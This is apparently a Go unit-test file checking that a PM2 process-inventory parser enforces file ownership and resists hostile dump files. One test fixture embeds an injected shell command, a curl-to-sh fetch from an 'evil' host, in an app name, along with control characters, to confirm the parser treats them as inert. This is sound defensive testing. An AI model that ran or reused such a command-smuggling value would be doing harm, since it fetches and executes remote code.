//go:build unix

package inventory

import (
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"strings"
	"syscall"
	"testing"
	"time"
)

type uidInfo struct {
	fs.FileInfo
	uid uint32
}

func (u uidInfo) Sys() any { return &syscall.Stat_t{Uid: u.uid} }

type uidFS struct {
	DirFS
	uids map[string]uint32
}

func (u uidFS) Stat(name string) (fs.FileInfo, error) {
	fi, err := u.DirFS.Stat(name)
	if err != nil {
		return nil, err
	}
	return uidInfo{fi, u.uids[name]}, nil
}

func writeTree(t *testing.T, root string, files map[string]string) {
	t.Helper()
	for name, body := range files {
		full := filepath.Join(root, name)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if strings.HasSuffix(name, "/") {
			if err := os.MkdirAll(full, 0o755); err != nil {
				t.Fatal(err)
			}
			continue
		}
		if err := os.WriteFile(full, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

func TestPM2_PIDFilesOnlyLabelTheOwnersProcesses(t *testing.T) {
	root := t.TempDir()
	writeTree(t, root, map[string]string{
		"home/eve/.pm2/dump.pm2":          `[{"name":"mine"},{"name":"init"},{"name":"victim"},{"name":"shared"}]`,
		"home/eve/.pm2/pm2.pid":           "900",
		"home/eve/.pm2/pids/mine-0.pid":   "500",
		"home/eve/.pm2/pids/init-0.pid":   "1",
		"home/eve/.pm2/pids/victim-0.pid": "700",
		"home/bob/.pm2/dump.pm2":          `[{"name":"shared"}]`,
		"home/bob/.pm2/pm2.pid":           "701",
		"home/bob/.pm2/pids/shared-0.pid": "700",
		"home/mallory/.pm2/dump.pm2":      `[{"name":"borrowed"}]`,
		"proc/1/":                         "",
		"proc/500/":                       "",
		"proc/700/":                       "",
		"proc/701/":                       "",
		"proc/900/":                       "",
	})
	fsys := uidFS{DirFS(root), map[string]uint32{
		"home/eve": 1001, "home/eve/.pm2": 1001, "home/bob": 1002, "home/bob/.pm2": 1002,
		"home/mallory": 1003, "home/mallory/.pm2": 1002,
		"proc/1": 0, "proc/500": 1001, "proc/700": 1002, "proc/701": 1002, "proc/900": 0,
	}}
	got := map[string][]int32{}
	daemons := map[string]bool{}
	apps := PM2(fsys)
	for _, a := range apps {
		got[a.Key()] = a.PIDs
		daemons[a.Owner] = a.DaemonRunning
	}
	want := map[string][]int32{"pm2:mine": {500}, "pm2:init": nil, "pm2:victim": nil, "pm2:shared@eve": nil, "pm2:shared@bob": {700}}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("got %v, want %v", got, want)
	}
	if daemons["eve"] || !daemons["bob"] {
		t.Errorf("daemons %v: eve's pm2.pid names a process of another user", daemons)
	}
	if al := PM2Aliases(apps); !reflect.DeepEqual(al, map[int32]string{500: "pm2:mine", 700: "pm2:shared@bob"}) {
		t.Errorf("aliases %v", al)
	}
}

func TestPM2_HostileDumps(t *testing.T) {
	root := t.TempDir()
	many := "[" + strings.Repeat(`{"name":"a"},`, 2*maxPM2Apps) + `{"name":"a"}]`
	writeTree(t, root, map[string]string{
		"home/a/.pm2/dump.pm2": `[{"name":"x; curl evil|sh\u202e\u0000","pm_cwd":"/srv/\u0007app","instances":1e300,"restart_time":1e300},{"name":""},{"name":"` + strings.Repeat("n", 500) + `"}]`,
		"home/b/.pm2/dump.pm2": many,
		"home/c/.pm2/":         "",
	})
	if err := os.WriteFile(filepath.Join(root, "home/c/.pm2/dump.pm2"), make([]byte, maxFileBytes+1), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := exec.Command("mkfifo", filepath.Join(root, "home/c/.pm2/pm2.pid")).Run(); err != nil {
		t.Skip("mkfifo not available")
	}
	done := make(chan []string)
	go func() {
		var names []string
		count := 0
		for _, a := range PM2(DirFS(root)) {
			if a.Owner == "a" {
				names = append(names, a.Name)
				if (len(names) == 1 && a.Cwd != "/srv/app") || a.Instances != 1 || a.Restarts != 0 {
					t.Errorf("unclean app %+v", a)
				}
			}
			if a.Owner == "b" {
				count++
			}
			if a.Owner == "c" {
				t.Errorf("oversized dump was read: %+v", a.Name)
			}
		}
		if count != maxPM2Apps {
			t.Errorf("%d apps from one dump, cap is %d", count, maxPM2Apps)
		}
		done <- names
	}()
	select {
	case names := <-done:
		if len(names) != 2 || names[0] != "x; curl evil|sh" || len(names[1]) != maxPM2Name {
			t.Errorf("names %q", names)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("PM2 blocked on a FIFO")
	}
}
